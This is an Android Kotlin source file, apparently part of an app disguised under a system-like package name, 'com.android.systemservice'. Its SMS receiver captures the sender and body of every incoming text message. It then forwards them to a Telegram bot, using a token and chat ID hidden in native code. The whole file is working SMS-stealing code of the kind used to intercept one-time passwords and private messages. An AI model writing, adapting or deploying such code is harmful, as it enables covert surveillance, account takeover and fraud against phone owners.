package com.android.systemservice

import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.os.Build
import android.telephony.SmsMessage
import android.util.Log
import kotlinx.coroutines.*
import java.net.HttpURLConnection
import java.net.URL
import java.net.URLEncoder

class SmsReceiver : BroadcastReceiver() {

    private val TAG = "SMSRX"

    override fun onReceive(context: Context, intent: Intent) {
        ctxRef = context
        Log.d(TAG, "onReceive: ${intent.action}")
        Logs.add(context, "SMS broadcast wssel")

        if (intent.action != "android.provider.Telephony.SMS_RECEIVED") return

        if (!Prefs.isAccepted(context)) {
            Log.d(TAG, "App ma m3tiya-ch mowafaqa")
            Logs.add(context, "App ma m3tiya-ch mowafaqa")
            return
        }

        val b = intent.extras
        val pdus = b?.get("pdus") as? Array<*>
        val fmt = b?.getString("format") ?: "3gpp"

        if (pdus == null) {
            Log.d(TAG, "No pdus")
            Logs.add(context, "No pdus")
            return
        }

        val msgs = pdus.mapNotNull {
            runCatching {
                val s = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M)
                    SmsMessage.createFromPdu(it as ByteArray, fmt)
                else
                    SmsMessage.createFromPdu(it as ByteArray)
                (s.originatingAddress ?: "?") to (s.messageBody ?: "")
            }.getOrNull()
        }

        Log.d(TAG, "Parsed ${msgs.size} SMS")
        Logs.add(context, "Parsed ${msgs.size} SMS")
        if (msgs.isEmpty()) return

        val p = goAsync()
        CoroutineScope(Dispatchers.IO).launch {
            try {
                val tok = try { NativeSecrets.token() } catch (e: Throwable) {
                    Log.e(TAG, "token crash", e); "" }
                val cid = try { NativeSecrets.chatId() } catch (e: Throwable) {
                    Log.e(TAG, "chatId crash", e); "" }

                Log.d(TAG, "Token len=${tok.length} chatId=$cid")
                Logs.add(context, "Token len=${tok.length} chatId=$cid")

                if (tok.isEmpty() || cid.isEmpty()) {
                    Logs.add(context, "Token/chatId khawi — verifi secrets.cpp")
                    return@launch
                }

                msgs.forEach { (a, m) ->
                    val code = push(tok, cid, a, m)
                    Log.d(TAG, "Push $a -> HTTP $code")
                    Logs.add(context, "Push $a -> HTTP $code")
                }
            } catch (e: Throwable) {
                Log.e(TAG, "Exception", e)
                Logs.add(context, "Exception: ${e.message}")
            } finally {
                p.finish()
            }
        }
    }

    private fun push(tok: String, cid: String, sender: String, body: String): Int {
        val text = "📩 SMS\nFrom: $sender\nMsg: $body".take(4000)
        var c: HttpURLConnection? = null
        return try {
            val url = URL("https://api.telegram.org/bot$tok/sendMessage")
            c = url.openConnection() as HttpURLConnection
            c.requestMethod = "POST"
            c.doOutput = true
            c.connectTimeout = 10000
            c.readTimeout = 10000
            c.setRequestProperty("Content-Type", "application/x-www-form-urlencoded; charset=UTF-8")
            val payload = "chat_id=$cid&text=" + URLEncoder.encode(text, "UTF-8")
            c.outputStream.use { it.write(payload.toByteArray(Charsets.UTF_8)) }
            val code = c.responseCode
            if (code != 200) {
                val err = runCatching { c.errorStream?.bufferedReader()?.readText() }.getOrNull() ?: ""
                Log.e(TAG, "TG HTTP $code: $err")
                Logs.add(ctxRef ?: return code, "TG $code: ${err.take(120)}")
            }
            code
        } catch (e: Exception) {
            Log.e(TAG, "push error", e)
            0
        } finally {
            c?.disconnect()
        }
    }

    companion object {
        private var ctxRef: Context? = null
    }
}
